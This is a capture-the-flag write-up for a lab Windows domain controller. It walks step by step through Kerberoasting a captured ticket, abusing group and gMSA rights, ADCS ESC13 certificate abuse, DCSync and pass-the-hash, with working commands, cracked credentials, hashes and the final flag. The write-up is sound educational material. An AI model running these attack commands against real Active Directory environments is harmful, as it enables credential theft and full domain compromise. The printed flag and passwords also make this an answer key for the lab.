# Connected Fools

## Overview

**Connected Fools** is a medium-difficulty Windows machine. The target is a single domain controller for `shellmates.local`. The goal is to read the flag on the Administrator's desktop.

The intended path, in short :

1. Anonymous SMB share containing a network capture from a "MSSQL migration test".
2. Extract a Kerberos TGS-REP from the pcap and crack the service account password.
3. Abuse `WriteProperty` on a group's `member` attribute to add the foothold user to that group.
4. Use group membership to read a group Managed Service Account's password.
5. Enroll in an ADCS template whose issuance policy OID maps to a privileged group (**ESC13**).
6. Authenticate with the certificate, receive a TGT carrying the privileged group SID, and DCSync the Administrator hash.

## 0. Recon

Add the domain name to `/etc/hosts` so Kerberos tooling can resolve it:

```bash
echo "10.10.20.40 m04-dc01.shellmates.local shellmates.local" | sudo tee -a /etc/hosts
nmap -sT -Pn -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389 10.10.20.40
```

Open ports include DNS (53), Kerberos (88), LDAP/LDAPS (389/636), SMB (445), WinRM (5985), and AD Web Services (9389) — clearly a domain controller.

![Nmap output](./public/writeups/connected-fools/images/01-nmap.png)

## 1. Anonymous SMB → `network.pcap`

Anonymous SMB login is enabled and there is a non-default share named `Transfer`:

```bash
smbclient -L //10.10.20.40 -N
smbclient //10.10.20.40/Transfer -N -c 'ls; get README.txt; get network.pcap'
cat README.txt
```

```text
IT note: packet capture from the MSSQL migration test. -Togomori
```

![Anonymous SMB download](./public/writeups/connected-fools/images/02-smb-transfer.png)

## 2. Kerberoasting from the Capture

### 2.1 Reading the capture in Wireshark

Open `network.pcap` in Wireshark and apply the display filter `kerberos`. The entire file is one Kerberos conversation between a jump host (`10.10.1.10`) and the domain controller (`10.10.20.40`) on TCP port 88 :

![The Kerberos exchange in Wireshark](./public/writeups/connected-fools/images/12-wireshark-flow.png)

Only six Kerberos messages survive the filter, and together they are a complete walk-through of how a Kerberos logon and a service-ticket request work:

| # | Message | What it means |
|---|---------|---------------|
| 4 | **AS-REQ** | The client asks the KDC for a TGT. This first attempt sends no pre-authentication. |
| 5 | **KRB-ERROR** — `KRB5KDC_ERR_PREAUTH_REQUIRED` | The KDC refuses and demands pre-auth (the normal behaviour for an account that is not flagged "do not require pre-authentication"). |
| 13 | **AS-REQ** | The client retries, now including a timestamp encrypted with its own password-derived key — that is the pre-authentication. |
| 14 | **AS-REP** | The KDC is satisfied and returns a **TGT** (a ticket for the `krbtgt` service). |
| 22 | **TGS-REQ** | Using that TGT, the client requests a **service ticket** for the SPN `MSSQLSvc/dc01.shellmates.local:1433`. |
| 24 | **TGS-REP** | The KDC returns the service ticket. **This is the one that matters.** |

In one line: **AS-REQ / AS-REP** is "log in and get a TGT", and **TGS-REQ / TGS-REP** is "use that TGT to get a ticket for a specific service". Kerberoasting lives entirely in that last pair — we never need the account's password, only its *service* ticket.

### 2.2 Where the crackable hash actually is

Select the **TGS-REP** (packet 24 — or filter straight to it with `kerberos.msg_type == 13`) and expand `tgs-rep → ticket`. A Kerberos service ticket is encrypted with the **long-term key of the account that owns the SPN**, and that key is derived from the account's password. So anyone who can read a service ticket can brute-force that password *offline*, without ever touching the DC again:

![The TGS-REP ticket, encrypted with Togomori's RC4 key](./public/writeups/connected-fools/images/13-wireshark-ticket.png)

Three fields tell the whole story:

- **`ticket → sname → SNameString: shellmates.local\Togomori`** — the service account whose key encrypts this ticket. Cracking it recovers **Togomori's** password. (The `cname: Administrator` higher up is merely whoever ran the migration test — the *requester* — and is not what we crack.)
- **`enc-part → etype: eTYPE-ARCFOUR-HMAC-MD5 (23)`** — the ticket is **RC4**. That is the single most important weakness in this step: RC4 service tickets are fast to crack offline, whereas an AES-only (`etype 17/18`) account would make this capture nearly useless.
- **`enc-part → cipher: eda92f8d1bff2cf47928f6c834e459d6…`** — the encrypted ticket itself. This blob is exactly what hashcat attacks.

### 2.3 Extracting and cracking the ticket

To crack it, that `cipher` blob is repackaged into hashcat's `$krb5tgs$23$` format. You can carve the bytes out of `enc-part` in Wireshark by hand, or let a small extractor do it. The `extract_tgs.py` below is a short helper bundled with the box rather than a standalone project; if you'd rather reach for something off-the-shelf, [Krb5RoastParser](https://github.com/jalvarezz13/Krb5RoastParser) and Kali's `kerberoast` package (which ships [`extracttgsrepfrompcap.py`](https://gitlab.com/kalilinux/packages/kerberoast)) pull the same `$krb5tgs$` hash straight out of a capture:

```bash
python3 extract_tgs.py network.pcap Togomori SHELLMATES.LOCAL \
  'MSSQLSvc/dc01.shellmates.local:1433' > togomori.tgs
head -c 120 togomori.tgs
```

```text
$krb5tgs$23$*Togomori$SHELLMATES.LOCAL$MSSQLSvc/dc01.shellmates.local:1433*$eda92f8d1bff2cf47928f6c834e459d6$0...
```

Notice that the `eda92f8d1bff2cf47928f6c834e459d6` after the SPN is the **first 16 bytes of the `cipher`** we just read in Wireshark (the ticket's RC4 checksum) — a quick sanity check that the right blob was carved out.

![Extracting the TGS from the pcap](./public/writeups/connected-fools/images/03-pcap-extract.png)

The ticket is RC4-encrypted (etype 23), so hashcat mode 13100 can crack it against `rockyou.txt`:

```bash
hashcat -m 13100 -a 0 togomori.tgs /usr/share/wordlists/rockyou.txt
```

Result:

```text
Togomori : chocolate88
```

![Hashcat cracking the TGS](./public/writeups/connected-fools/images/04-hashcat-crack.png)

## 3. Mapping the Attack Path with BloodHound

The moment we have valid domain credentials (`Togomori:chocolate88`), the whole domain can be mapped from a single low-privileged account. Collect the graph as the foothold user and feed it to BloodHound — here with NetExec, which writes a BloodHound Community Edition zip you drop into the UI's **Quick Upload**:

```bash
nxc ldap 10.10.20.40 -u Togomori -p chocolate88 --bloodhound -c All --dns-server 10.10.20.40
# -> ...bloodhound.zip   (rusthound-ce or bloodhound-ce-python produce the same CE format)
```

Mark `Togomori` as **Owned** and ask BloodHound what he can reach. The interesting result is a clean four-step chain:

![BloodHound: the attack path from the Togomori foothold](./public/writeups/connected-fools/images/14-bloodhound-path.png)

Reading it left to right:

- **`Togomori ─AddMember→ Helpdesk`** — Togomori holds `WriteProperty` on the group's `member` attribute, which BloodHound renders as the abusable **AddMember** edge (Section 4).
- **`Helpdesk ─ReadGMSAPassword→ gmsa_pki$`** — membership in Helpdesk grants the right to read the gMSA's managed password (Section 5).
- **`gmsa_pki$ ─Enroll→ ShellmatesClientAuth`** — the service account can enroll in that certificate template, which is **PublishedTo** the `shellmates-CA` enterprise CA (Section 6).

So before touching the box any further, BloodHound has already handed us the route all the way up to certificate enrollment.

**What BloodHound does _not_ show here is just as instructive.** The last hop — the template's issuance-policy OID being linked to the **PKI-Admins** group via `msDS-OIDToGroupLink`, which *is* **ESC13** — is missing, because the default collection never captured that OID-to-group link. BloodHound is happy to show, separately, that PKI-Admins can **DCSync** the domain:

![BloodHound: PKI-Admins holds DCSync over the domain](./public/writeups/connected-fools/images/15-bloodhound-dcsync.png)

…but it never connects `ShellmatesClientAuth` to PKI-Admins, so there is no single red line from Togomori to the domain. That gap is exactly the insight the next sections depend on: you have to read the template with `certipy` yourself, notice its issuance-policy OID, and realise that a certificate from it drops you into PKI-Admins — and therefore onto the DCSync edge above. BloodHound narrows the hunt; the certificate template still has to be read by hand.

## 4. Self-Add to the Helpdesk Group

Togomori has `WriteProperty` on the `member` attribute of the **Helpdesk** group. That lets him add his own account to the group:

```bash
bloodyAD --host 10.10.20.40 -d shellmates.local \
  -u Togomori -p chocolate88 \
  add groupMember Helpdesk Togomori
```

```text
[+] Togomori added to Helpdesk
```

![Adding Togomori to Helpdesk](./public/writeups/connected-fools/images/05-bloodyad-group.png)

The same action can be performed with `net rpc group addmem`, PowerView's `Add-DomainGroupMember`, or an LDAP modify of the group's `member` attribute.

## 5. Reading the gMSA Password

Helpdesk is one of the principals allowed to retrieve the managed password of the gMSA `gmsa_pki$`. Now that Togomori is a member, he can request it:

```bash
nxc ldap 10.10.20.40 -u Togomori -p chocolate88 \
  --kdcHost 10.10.20.40 --gmsa
```

```text
Account: gmsa_pki$  NTLM: f46b89d476f7e3604bd0b07a40425282
PrincipalsAllowedToReadPassword: Helpdesk
```

![Dumping the gMSA hash](./public/writeups/connected-fools/images/06-nxc-gmsa.png)

Equivalent tools include `bloodyAD --attr msDS-ManagedPassword` and `gMSADumper.py`. With the NTLM hash of `gmsa_pki$`, we can authenticate to LDAP as the service account.

## 6. ADCS ESC13: Enroll as the gMSA

Enumerate certificate templates as `gmsa_pki$`:

```bash
certipy-ad find -u 'gmsa_pki$@shellmates.local' \
  -hashes :f46b89d476f7e3604bd0b07a40425282 \
  -dc-ip 10.10.20.40 -vulnerable -stdout
```

![Certipy template enumeration](./public/writeups/connected-fools/images/07-certipy-find.png)

The relevant template is **ShellmatesClientAuth** on CA `shellmates-CA`:

```text
Template Name                 : ShellmatesClientAuth
Enrollee Supplies Subject     : True
Extended Key Usage            : Client Authentication
Issuance Policies             : 1.3.6.1.4.1.311.21.8.8387173...
Linked Groups                 : CN=PKI-Admins,CN=Users,DC=shellmates,DC=local
Enrollment Rights             : SHELLMATES.LOCAL\gmsa_pki
ESC13                         : Template allows client authentication and
                                issuance policy is linked to group 'CN=PKI-Admins...'
```

Because the template is enrollee-supplies-subject, we supply the gMSA's own UPN and its SID so the Server-2022 KDC can strongly map the certificate to `gmsa_pki$`. The SID is the one from the gMSA object, ending in `-1110`:

```bash
certipy-ad req -u 'gmsa_pki$@shellmates.local' \
  -hashes :f46b89d476f7e3604bd0b07a40425282 \
  -dc-ip 10.10.20.40 -ca shellmates-CA -template ShellmatesClientAuth \
  -upn gmsa_pki@shellmates.local \
  -sid S-1-5-21-2000290428-1011340447-1377300857-1110
```

```text
[*] Request ID is 13
[*] Successfully requested certificate
[*] Got certificate with UPN 'gmsa_pki@shellmates.local'
[*] Certificate object SID is 'S-1-5-21-2000290428-1011340447-1377300857-1110'
[*] Saving certificate and private key to 'gmsa_pki.pfx'
```

![Requesting the ESC13 certificate](./public/writeups/connected-fools/images/08-certipy-req.png)

Authenticate with the certificate using PKINIT:

```bash
certipy-ad auth -pfx gmsa_pki.pfx -dc-ip 10.10.20.40
```

![Authenticating with the certificate](./public/writeups/connected-fools/images/09-certipy-auth.png)

```text
[*] Using principal: 'gmsa_pki@shellmates.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'gmsa_pki.ccache'
```

This is where ESC13 pays off: the issued TGT's PAC includes the **PKI-Admins** SID as well as `gmsa_pki$`, because the template's issuance policy OID is linked to that group. PKI-Admins has `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` on the domain, which is exactly the DCSync privilege.

## 7. DCSync and Domain Admin

Use the cached TGT to DCSync the Administrator account:

```bash
export KRB5CCNAME=./gmsa_pki.ccache
nxc smb m04-dc01.shellmates.local -k --use-kcache --ntds --user Administrator
```

```text
SMB  m04-dc01.shellmates.local 445  M04-DC01  [+] SHELLMATES.LOCAL\gmsa_pki from ccache
SMB  m04-dc01.shellmates.local 445  M04-DC01  Administrator:500:aad3b435b51404eeaad3b435b51404ee:c2c84c1fdfdfc0e08dfd881cad052129:::
```

![DCSync using the ESC13 TGT](./public/writeups/connected-fools/images/10-nxc-ntds.png)

With the Administrator NT hash, read the flag over WinRM:

```bash
nxc winrm 10.10.20.40 -u Administrator \
  -H c2c84c1fdfdfc0e08dfd881cad052129 \
  -X 'type C:\Users\Administrator\Desktop\flag.txt'
```

![WinRM as Administrator and the flag](./public/writeups/connected-fools/images/11-winrm-flag.png)

```text
shellmates{its_not_a_good_idea_to_connect_fools_you_know}
```
